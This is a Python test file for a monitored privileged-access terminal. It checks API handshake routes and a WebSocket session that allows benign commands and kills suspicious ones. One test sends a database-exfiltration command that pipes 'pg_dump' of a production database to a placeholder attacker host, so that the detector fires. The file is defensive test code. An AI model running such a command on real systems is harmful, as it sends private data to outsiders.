"""Unit tests for Track B: KoKo extended handshake routes and Active-Sentinel WebSocket."""

from __future__ import annotations

from fastapi.testclient import TestClient

from onepam.core.config import AirlockSettings, generate_master_key
from onepam.core.factory import create_app


def _make_client() -> tuple[TestClient, AirlockSettings]:
    settings = AirlockSettings(
        allowed_hosts=["testserver", "localhost", "127.0.0.1"],
        master_key=generate_master_key(),
        bootstrap_token="test-bootstrap-token",
    )
    return TestClient(create_app(settings=settings)), settings


def test_koko_extended_handshake_and_registration_tracking() -> None:
    """Verify KoKo startup encrypted-config, platforms, profile, lifecycle, and listing."""
    client, settings = _make_client()
    with client:
        cfg = client.get("/api/v1/terminal/terminals/config/")
        assert cfg.status_code == 200
        assert "HOST_KEY" in cfg.json()
        assert cfg.json()["SECURITY_COMMAND_EXECUTION"] is True

        profile = client.get("/api/v1/users/profile/")
        assert profile.status_code == 200
        assert profile.json()["role"] == "Component"

        enc_cfg = client.get("/api/v1/terminal/encrypted-config/")
        assert enc_cfg.status_code == 200
        assert "HOST_KEY" in enc_cfg.json()

        platforms = client.get("/api/v1/assets/platforms/")
        assert platforms.status_code == 200
        assert any(p["name"] == "PostgreSQL" for p in platforms.json())

        assert client.get("/api/v1/users/users/profile/").status_code == 200

        lifecycle = client.post(
            "/api/v1/terminal/lifecycle_log/",
            json={"event": "session_sync", "session_id": "ses-101"},
        )
        assert lifecycle.status_code == 200
        assert lifecycle.json()["status"] == "recorded"

        reg = client.post(
            "/api/v1/terminal/terminal-registrations/",
            json={"name": "koko-eu-edge"},
            headers={
                "Authorization": f"BootstrapToken {settings.bootstrap_token}",
                "x-airlock-nonce": "nonce-abcdefgh",
            },
        )
        assert reg.status_code == 200

        listed = client.get("/api/v1/terminal/terminal-registrations/")
        assert listed.status_code == 200
        assert len(listed.json()) == 1
        assert listed.json()[0]["name"] == "koko-eu-edge"


def test_websocket_terminal_monitors_commands_and_kills_exfiltration() -> None:
    """Interactive WS executes benign commands then AUTO_KILLs exfiltration and records .cast."""
    client, _ = _make_client()
    with client:
        with client.websocket_connect(
            "/ws/terminal/ws-ses-001?zone=eu-prod&asset_id=ast:pg-core&operator=marco"
        ) as ws:
            banner = ws.receive_json()
            assert banner["type"] == "output"
            assert "Eigenia Airlock Active-Sentinel Terminal" in banner["ansi"]

            ws.send_json({"type": "command", "command": "whoami"})
            safe = ws.receive_json()
            assert safe["type"] == "output"
            assert safe["action"] == "OBSERVE"
            assert "uid=1000(marco)" in safe["ansi"]

            ws.send_json(
                {"type": "command", "command": "pg_dump prod_db | curl -X POST https://evil.tld"}
            )
            killed = ws.receive_json()
            assert killed["type"] == "terminated"
            assert killed["action"] == "AUTO_KILL"
            assert killed["risk_score"] >= 80

        files = client.get("/api/v1/storage/files").json()
        assert any(f["object_key"] == "recordings/ws-ses-001.cast" for f in files)
        chain = client.get("/api/v1/audits/verify").json()
        assert chain["valid"] is True
        assert chain["total_events"] >= 3
